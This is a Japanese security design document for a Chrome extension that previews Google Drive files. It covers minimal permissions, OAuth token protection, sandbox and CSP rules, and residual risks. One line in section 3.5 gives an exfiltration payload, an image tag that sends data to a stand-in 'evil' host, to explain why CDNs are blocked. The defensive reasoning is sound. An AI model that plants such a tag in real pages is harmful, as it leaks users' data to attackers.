# SECURITY - セキュリティ / プライバシー

DriveWebPreviewer の権限最小化・トークン保護・プライバシー方針を定義する。

## 1. 基本原則（プライバシーファースト）

本拡張の存在意義は「外部サービスに Drive の権限を渡さずにプレビューする」こと。したがって：

- **Drive ファイルの内容（バイト列）を、拡張外のサーバーや外部ページへ一切送信・経由させない**。取得・描画は拡張内部（background の Service Worker → `chrome-extension://` のプレビュータブ）で完結する
- Drive データ取得の通信先は Google API（`*.googleapis.com`）に限定する
- 解析・テレメトリ目的であってもファイル内容や ID を外部送信しない

> **外部ページ非依存**: 一般公開向けに `drive.file` ＋ Google Picker（外部ホスト）方式を検討したが、トークンを外部ページへ渡さない方針を優先し**採用を見送った**（経緯は `PICKER.md`）。現行は `drive.readonly` ＋ content-script の「Web プレビュー」1 クリックで、**Drive データもトークンも外部を一切経由しない**。

## 2. 権限最小化

### manifest.json

| 項目 | 方針 |
|------|------|
| `permissions` | `identity`・`storage` のみ。`chrome.tabs.create` は `tabs` 権限不要のため `tabs` は付けない（「閲覧履歴の読み取り」警告を避ける） |
| `host_permissions` | `https://www.googleapis.com/*`（Drive API）のみに限定 |
| `content_scripts.matches` | `https://drive.google.com/*` に限定 |
| OAuth スコープ | `drive.readonly`（読み取り専用。`auth.ts` の `OAUTH_SCOPES`） |
| `content_security_policy` | `sandbox` 用の CSP を明示する。拡張ページには MV3 の既定 CSP が適用され、SW はプレビュー応答に追加の CSP を設定する |
| `web_accessible_resources` | 登録なし。プレビュータブは拡張の background が開く |

スコープ・権限の追加は影響が大きいため**人間が判断する**（CLAUDE.md）。

## 3. トークン保護

- `chrome.identity` 経由でのみ取得し、クライアントシークレットは持たない
- アクセストークンは `chrome.storage.session` に保存する。ログ出力と永続ストレージへの平文保存を禁止する
- Drive API が 401 を返した場合は、`invalidate` で該当するキャッシュを破棄して再取得する（`AUTH.md`）

## 3.5 プレビュー対象の JavaScript の隔離

Drive やデモに含まれる JavaScript を実行するのは、不透明オリジンのサンドボックスに限る。自己完結 HTML と相対サブリソースをすべてインライン化できた HTML は、このサンドボックスで `<script>` や `onclick` を実行できる（`SANDBOX_PREVIEW.md`）。従来表示にフォールバックした HTML と Markdown 内の生 HTML では、インライン JS と `<script src>` の両方をブロックする。

サンドボックス CSP は privacy-first 方針に合わせ `default-src 'none'` を基準にし、**`connect-src 'none'` でプレビュー対象 JS の外部通信を遮断**、`allow-forms`/`allow-popups` も付けない。サンドボックスは不透明オリジン＋`allow-same-origin` なしのため、`chrome.identity` トークン・拡張ストレージ・Cookie にはそもそもアクセスできない。

**外部 CDN を意図的に非対応とした判断**: sandbox CSP に `https:` を加えれば CDN（Tailwind/Chart.js 等）は動くが、`<img src="https://evil/?d=…">` のような **GET によるデータ流出（exfiltration）経路**が開く。これは `connect-src 'none'` では防げない（img/script/font のロードは connect-src の管轄外）。サンドボックスはトークン・ファイルにアクセスできないため流出するのはプレビュー対象 HTML 由来の情報に限られるが、対象が第三者由来・改ざん済みの可能性もあるため、**流出経路をゼロにすることを優先し CDN は許可しない**。`data:`/`blob:` のみ許可。CDN を使うページはその部分だけ動かない（ローカル資産＋インライン JS は動く）。

## 4. Service Worker の応答による防御

共有された HTML や Markdown 内のコードが `chrome-extension://` オリジンで実行されると、`chrome.storage.session` の OAuth トークンや `chrome.identity` などの拡張 API にアクセスできる。これを防ぐため、Drive・デモの両方に次の制御を適用する。

1. `script`・worker・worklet 系の要求は、セッション、キャッシュ、配信元を参照する前に `403` で拒否する。
2. エラー、Range、ストリーミング、キャッシュ対象を含むすべてのプレビュー応答に `X-Content-Type-Options: nosniff` を付ける。
3. JavaScript の MIME タイプは、直接プレビューしたときにソースを表示できるよう `text/plain; charset=utf-8` に置き換える。
4. プレビュー応答に CSP を付けて MV3 の既定 CSP と併用する。取得したファイルの直接配信と通常の Markdown は `script-src 'none'` を指定し、サンドボックスのホストは `preview-host.js`、Mermaid を含む Markdown は同梱の `assets/mermaid/` 配下（Mermaid のランタイムと分割された塊だけを置くフォルダー）だけを許可する。`assets/` 直下の `preview-host.js` など、Mermaid 以外の同梱スクリプトは Markdown の応答からは読み込めない（`MERMAID.md` 3 節）。エラーページは `default-src 'none'` を基本とし、本文に埋め込むメッセージと詳細を HTML エスケープする。

## 4.5 既知の制約・残存リスク

- 従来表示（サンドボックスに入らない HTML）と Markdown の表示では、ページ自身が参照する外部の画像・CSS・`<iframe>`・`<form>` の送信先を制限していない。これらの応答の CSP が指定するのは `script-src`・`object-src`・`base-uri` だけである（4 節）。
- これらの表示では JavaScript を実行しないため、ページから OAuth トークン・拡張 API（`chrome.*`）・Drive の他のファイルには届かない。
- サンドボックス表示は `img-src data: blob:` などで外部からの読み込みを止めており（3.5 節、`SANDBOX_PREVIEW.md`）、従来表示・Markdown とは方針が違う。
- Mermaid を含む Markdown の応答は `script-src` で `assets/mermaid/` 配下を許可するため、Markdown 内の生 HTML から、このフォルダーにある同梱スクリプト（Mermaid のランタイムと塊。どれも拡張に同梱した自分のコード）を読み込ませることはできる。Drive 由来のコードは実行されず、`assets/` 直下の `preview-host.js` など他の同梱スクリプトも読み込めない（実ブラウザーの検査 D で確かめる。`TESTING.md` 3.1 節）。

## 5. 機密値の管理

- OAuth クライアントシークレット・API キー・サービスアカウント鍵をリポジトリに置かない（`.gitignore` / `.claude/settings.json` の deny で機械的にも抑止）
- `manifest.json` の `client_id` は公開値のためコミット可

## 6. 関連

`AUTH.md` / `ARCHITECTURE.md`
